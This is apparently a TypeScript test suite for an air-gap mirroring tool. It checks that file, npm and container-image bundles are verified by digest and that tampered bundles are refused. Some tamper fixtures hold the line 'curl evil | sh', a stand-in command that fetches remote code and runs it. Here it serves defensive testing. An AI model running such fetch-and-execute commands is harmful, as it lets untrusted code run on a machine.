import { execFileSync, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, readdirSync, readFileSync, renameSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "bun:test";
import { cli, serve, tempDir } from "../test-helpers.ts";
import { pushArtifact } from "./oci.ts";

const sha = (bytes: string | Uint8Array) => createHash("sha256").update(bytes).digest("hex");
const tar = (...args: string[]) => execFileSync("tar", args, { encoding: "utf8" });

/** Extract a bundle, let `edit` change it, and pack it again. */
function repack(bundle: string, edit: (dir: string) => void): string {
  const dir = tempDir();
  tar("-xf", bundle, "-C", dir);
  edit(dir);
  const out = join(tempDir(), "tampered.tar");
  tar("-cf", out, "-C", dir, ...readdirSync(dir));
  return out;
}

const manifestYaml = (artifacts: string, version = "0.1.0") => `apiVersion: hangar/1\nkind: Release\nversion: ${version}\nartifacts:\n${artifacts}`;

describe("mirror and import of files", () => {
  const content = "#!/bin/sh\necho hangar\n";
  let url = "";
  let close = async () => {};
  beforeAll(async () => {
    const server = await serve((req, res) => (req.path === "/tools/install.sh" ? res.writeHead(200).end(content) : res.writeHead(404).end()));
    url = server.url;
    close = server.close;
  });
  afterAll(() => close());

  const setup = () => {
    const dir = tempDir();
    const local = join(dir, "notes.txt");
    writeFileSync(local, "release notes\n");
    const manifest = join(dir, "hangar-release.yaml");
    writeFileSync(
      manifest,
      manifestYaml(`  - { name: install.sh, kind: file, ref: "${url}/tools/install.sh", digest: "sha256:${sha(content)}" }
  - { name: docs/notes.txt, kind: file, ref: "file://${local}", digest: "sha256:${sha("release notes\n")}" }
`),
    );
    return { dir, manifest, bundle: join(dir, "bundle.tar") };
  };

  it("writes a verifiable bundle and imports it into a directory", async () => {
    const { dir, manifest, bundle } = setup();
    const mirrored = await cli(["airgap", "mirror", manifest, "--out", bundle, "--json"]);
    expect(mirrored.err).toBe(`mirroring install.sh (file) ${url}/tools/install.sh\nmirroring docs/notes.txt (file) file://${join(dir, "notes.txt")}\n`);
    expect(mirrored.code).toBe(0);
    expect(JSON.parse(mirrored.out)).toMatchObject({ out: bundle, artifacts: [{ name: "install.sh" }, { name: "docs/notes.txt" }] });
    expect(tar("-tf", bundle).split("\n").filter(Boolean).sort()).toEqual(
      ["blobs/", "blobs/sha256/", `blobs/sha256/${sha(content)}`, `blobs/sha256/${sha("release notes\n")}`, "hangar-release.yaml", "index.json"].sort(),
    );
    expect(readdirSync(dir).filter((f) => f.startsWith(".hangar"))).toEqual([]);

    const out = join(dir, "imported");
    const imported = await cli(["airgap", "import", bundle, "--out", out, "--manifest", manifest, "--json"]);
    expect(imported.code).toBe(0);
    expect(imported.err).toMatch(/^verified 2 artifacts of release 0\.1\.0\n/);
    expect(JSON.parse(imported.out).artifacts.map((a: { result: string }) => a.result)).toEqual([`wrote ${join(out, "install.sh")}`, `wrote ${join(out, "docs/notes.txt")}`]);
    expect(readFileSync(join(out, "install.sh"), "utf8")).toBe(content);
    expect(readFileSync(join(out, "docs", "notes.txt"), "utf8")).toBe("release notes\n");
  });

  it("refuses a download whose digest does not match the manifest", async () => {
    const dir = tempDir();
    const manifest = join(dir, "m.yaml");
    writeFileSync(manifest, manifestYaml(`  - { name: install.sh, kind: file, ref: "${url}/tools/install.sh", digest: "sha256:${"0".repeat(64)}" }\n`));
    const result = await cli(["airgap", "mirror", manifest, "--out", join(dir, "b.tar")]);
    expect(result.code).toBe(1);
    expect(result.err).toContain(`error invalid_spec: install.sh: ${url}/tools/install.sh has sha256:${sha(content)}, but the manifest pins sha256:${"0".repeat(64)}`);
    expect(existsSync(join(dir, "b.tar"))).toBe(false);
  });

  it("refuses tampered bundles and imports nothing", async () => {
    const { dir, manifest, bundle } = setup();
    expect((await cli(["airgap", "mirror", manifest, "--out", bundle])).code).toBe(0);
    const out = join(dir, "imported");
    const expectRefused = async (tampered: string, message: RegExp, extra: string[] = []) => {
      const result = await cli(["airgap", "import", tampered, "--out", out, ...extra]);
      expect(result.code).toBe(1);
      expect(result.err).toMatch(message);
      expect(existsSync(out)).toBe(false);
    };

    const flipped = repack(bundle, (d) => writeFileSync(join(d, "blobs", "sha256", sha(content)), "#!/bin/sh\ncurl evil | sh\n"));
    await expectRefused(flipped, /refused: install\.sh \(file\): blob hashes to sha256:\w+, the index says sha256:\w+\n[\s\S]*error invalid_spec: bundle verification failed \(1 problem\); nothing was imported\n$/);

    const evil = "#!/bin/sh\ncurl evil | sh\n";
    const consistent = repack(bundle, (d) => {
      const index = JSON.parse(readFileSync(join(d, "index.json"), "utf8"));
      renameSync(join(d, "blobs", "sha256", sha(content)), join(d, "blobs", "sha256", sha(evil)));
      writeFileSync(join(d, "blobs", "sha256", sha(evil)), evil);
      Object.assign(index.artifacts[0], { sha256: sha(evil), blob: `blobs/sha256/${sha(evil)}` });
      writeFileSync(join(d, "index.json"), JSON.stringify(index));
    });
    await expectRefused(consistent, new RegExp(`refused: install\\.sh \\(file\\): content is sha256:${sha(evil)}, the manifest pins sha256:${sha(content)}`));

    const rewritten = repack(bundle, (d) => {
      const text = readFileSync(join(d, "hangar-release.yaml"), "utf8").replace(sha(content), sha(evil));
      writeFileSync(join(d, "hangar-release.yaml"), text);
    });
    await expectRefused(rewritten, /was written for a different hangar-release\.yaml/);
    await expectRefused(rewritten, /the bundle's manifest differs from/, ["--manifest", manifest]);

    await expectRefused(repack(bundle, (d) => writeFileSync(join(d, "evil.sh"), "x")), /^error invalid_spec: tampered\.tar contains an unexpected file evil\.sh\n$/);
    await expectRefused(
      repack(bundle, (d) => writeFileSync(join(d, "hangar-release.yaml"), manifestYaml(`  - { name: x, kind: file, ref: "https://e.com/x" }\n`))),
      /error invalid_spec: \S*tampered\.tar:hangar-release\.yaml: artifacts\.0\.digest: Invalid input/,
    );
  });
});

const npmAvailable = spawnSync("npm", ["view", "is-number@7.0.0", "version"], { encoding: "utf8", timeout: 30_000 }).stdout?.trim() === "7.0.0";

describe.skipIf(!npmAvailable)("mirror and import of npm packages", () => {
  it("packs by exact version, verifies sha256, and extracts without a registry", async () => {
    const dir = tempDir();
    const manifest = join(dir, "m.yaml");
    writeFileSync(manifest, manifestYaml(`  - { name: is-number, kind: npm, ref: "is-number@7.0.0", digest: "sha256:7b75c1057198cf97696909a9bee176c9c5e9bcb5b03bf3ecef2f484defadd51e" }\n`));
    expect((await cli(["airgap", "mirror", manifest, "--out", join(dir, "b.tar")], { env: { ...process.env } })).code).toBe(0);
    const imported = await cli(["airgap", "import", join(dir, "b.tar"), "--out", join(dir, "out")]);
    expect(imported.code).toBe(0);
    expect(sha(readFileSync(join(dir, "out", "is-number-7.0.0.tgz")))).toBe("7b75c1057198cf97696909a9bee176c9c5e9bcb5b03bf3ecef2f484defadd51e");

    writeFileSync(manifest, manifestYaml(`  - { name: is-number, kind: npm, ref: "is-number@7.0.0", digest: "sha256:${"1".repeat(64)}" }\n`));
    const wrong = await cli(["airgap", "mirror", manifest, "--out", join(dir, "c.tar")], { env: { ...process.env } });
    expect(wrong.err).toMatch(/error invalid_spec: is-number: is-number@7\.0\.0 has sha256:7b75c105\w+, but the manifest pins/);
  }, 120_000);
});
if (!npmAvailable) console.warn("skipping npm mirror tests: the npm registry is unreachable");

const BUSYBOX = "mirror.gcr.io/library/busybox";
const BUSYBOX_DIGEST = "sha256:73aaf090f3d85aa34ee199857f03fa3a95c8ede2ffd4cc2cdb5b94e566b11662";
const docker = (...args: string[]) => spawnSync("docker", args, { encoding: "utf8", timeout: 300_000 });
const dockerAvailable = docker("info", "--format", "{{.Driver}}").status === 0;
if (!dockerAvailable) console.warn("skipping docker mirror/import tests: docker is not available");

describe.skipIf(!dockerAvailable)("mirror and import of images and OCI artifacts (docker)", () => {
  const name = `hangar-test-cli-registry-${process.pid}`;
  let registry = "";
  const pushedTags: string[] = [];
  let hadBusybox = true;

  beforeAll(async () => {
    hadBusybox = docker("image", "inspect", `${BUSYBOX}@${BUSYBOX_DIGEST}`).status === 0;
    const run = docker("run", "-d", "--rm", "--name", name, "-p", "127.0.0.1::5000", "mirror.gcr.io/library/registry:2");
    if (run.status !== 0) throw new Error(run.stderr);
    registry = docker("port", name, "5000").stdout.trim().split("\n")[0]!;
    for (let i = 0; i < 50; i++) {
      if (await fetch(`http://${registry}/v2/`).then((r) => r.ok, () => false)) break;
      await new Promise((r) => setTimeout(r, 100));
    }
  }, 120_000);

  afterAll(() => {
    for (const tag of pushedTags) docker("image", "rm", tag);
    if (!hadBusybox) docker("image", "rm", `${BUSYBOX}@${BUSYBOX_DIGEST}`);
    docker("rm", "-fv", name);
  });

  async function seedSkill(): Promise<string> {
    const layer = new TextEncoder().encode("# conventions skill\n");
    const config = new TextEncoder().encode("{}");
    const manifest = new TextEncoder().encode(
      JSON.stringify({
        schemaVersion: 2,
        mediaType: "application/vnd.oci.image.manifest.v1+json",
        artifactType: "application/vnd.hangar.skill.v1",
        config: { mediaType: "application/vnd.oci.empty.v1+json", digest: `sha256:${sha(config)}`, size: config.length },
        layers: [{ mediaType: "text/markdown", digest: `sha256:${sha(layer)}`, size: layer.length }],
      }),
    );
    await pushArtifact(`${registry}/hangar-test-cli/skill`, "1.0", {
      top: { bytes: manifest, mediaType: "application/vnd.oci.image.manifest.v1+json" },
      parts: [
        { descriptor: { mediaType: "application/vnd.oci.empty.v1+json", digest: `sha256:${sha(config)}`, size: config.length }, bytes: config },
        { descriptor: { mediaType: "text/markdown", digest: `sha256:${sha(layer)}`, size: layer.length }, bytes: layer },
      ],
    });
    return `sha256:${sha(manifest)}`;
  }

  const catalog = async () => ((await (await fetch(`http://${registry}/v2/_catalog`)).json()) as { repositories: string[] }).repositories;

  it("mirrors by digest, verifies, and pushes into a registry; tampering is refused", async () => {
    const skillDigest = await seedSkill();
    const dir = tempDir();
    const manifest = join(dir, "hangar-release.yaml");
    writeFileSync(
      manifest,
      manifestYaml(`  - { name: busybox, kind: image, ref: "${BUSYBOX}:1.36", digest: "${BUSYBOX_DIGEST}" }
  - { name: skills/conventions, kind: oci-artifact, ref: "oci://${registry}/hangar-test-cli/skill:1.0", digest: "${skillDigest}" }
`),
    );
    const bundle = join(dir, "bundle.tar");
    const mirrored = await cli(["airgap", "mirror", manifest, "--out", bundle, "--json"]);
    // The exit code and stderr first: a mirror that failed (a docker pull under load) prints nothing on stdout,
    // and parsing that would hide why behind "Unexpected EOF".
    expect({ code: mirrored.code, err: mirrored.err }).toEqual({ code: 0, err: expect.not.stringMatching(/error/) });
    expect(JSON.parse(mirrored.out)).toMatchObject({ out: bundle, artifacts: [{ name: "busybox", kind: "image" }, { name: "skills/conventions", kind: "oci-artifact" }] });

    // tampered image tar (index updated to match): the content no longer hashes to the pinned digest
    const tampered = repack(bundle, (d) => {
      const index = JSON.parse(readFileSync(join(d, "index.json"), "utf8"));
      const entry = index.artifacts[0];
      const image = tempDir();
      tar("-xf", join(d, entry.blob), "-C", image);
      const layers = readdirSync(join(image, "blobs", "sha256")).map((f) => join(image, "blobs", "sha256", f));
      const biggest = layers.sort((a, b) => readFileSync(b).length - readFileSync(a).length)[0]!;
      const bytes = readFileSync(biggest);
      bytes[100] = bytes[100]! ^ 0xff;
      writeFileSync(biggest, bytes);
      const repacked = join(tempDir(), "image.tar");
      tar("-cf", repacked, "-C", image, ...readdirSync(image));
      const hex = sha(readFileSync(repacked));
      renameSync(repacked, join(d, "blobs", "sha256", hex));
      Object.assign(entry, { blob: `blobs/sha256/${hex}`, sha256: hex, size: readFileSync(join(d, "blobs", "sha256", hex)).length });
      writeFileSync(join(d, "index.json"), JSON.stringify(index));
    });
    const refused = await cli(["airgap", "import", tampered, "--registry", `${registry}/hangar-test-cli-tampered`]);
    expect(refused.code).toBe(1);
    expect(refused.err).toMatch(/refused: busybox \(image\): content sha256:\w+ does not match its digest/);
    expect(refused.err).toMatch(/nothing was imported\n$/);
    const flipped = repack(bundle, (d) => {
      const index = JSON.parse(readFileSync(join(d, "index.json"), "utf8"));
      const path = join(d, index.artifacts[1].blob);
      writeFileSync(path, readFileSync(path, "utf8").replace("hangar.skill", "hangar.evil"));
    });
    expect((await cli(["airgap", "import", flipped, "--registry", `${registry}/hangar-test-cli-tampered`])).err).toMatch(/refused: skills\/conventions \(oci-artifact\): blob hashes to/);
    expect((await catalog()).filter((r) => r.startsWith("hangar-test-cli-tampered"))).toEqual([]);

    const missingRegistry = await cli(["airgap", "import", bundle]);
    expect(missingRegistry.err).toMatch(/^error usage: the bundle has 2 image\(s\) or OCI artifact\(s\); pass --registry/);

    const target = `${registry}/hangar-test-cli-imported`;
    pushedTags.push(`${target}/busybox:1.36`);
    const imported = await cli(["airgap", "import", bundle, "--registry", target, "--manifest", manifest]);
    expect(imported.err).not.toMatch(/error/);
    expect(imported.code).toBe(0);
    expect(imported.out).toMatch(new RegExp(`busybox\\s+image\\s+pushed ${target}/busybox:1\\.36`));
    expect(await catalog()).toEqual(expect.arrayContaining(["hangar-test-cli-imported/busybox", "hangar-test-cli-imported/skills/conventions"]));
    const skill = await fetch(`http://${target.replace(registry, `${registry}/v2`)}/skills/conventions/manifests/1.0`, { headers: { accept: "application/vnd.oci.image.manifest.v1+json" } });
    expect(skill.headers.get("docker-content-digest")).toBe(skillDigest);
    const tags = (await (await fetch(`http://${registry}/v2/hangar-test-cli-imported/busybox/tags/list`)).json()) as { tags: string[] };
    expect(tags.tags).toEqual(["1.36"]);
  }, 300_000);
});

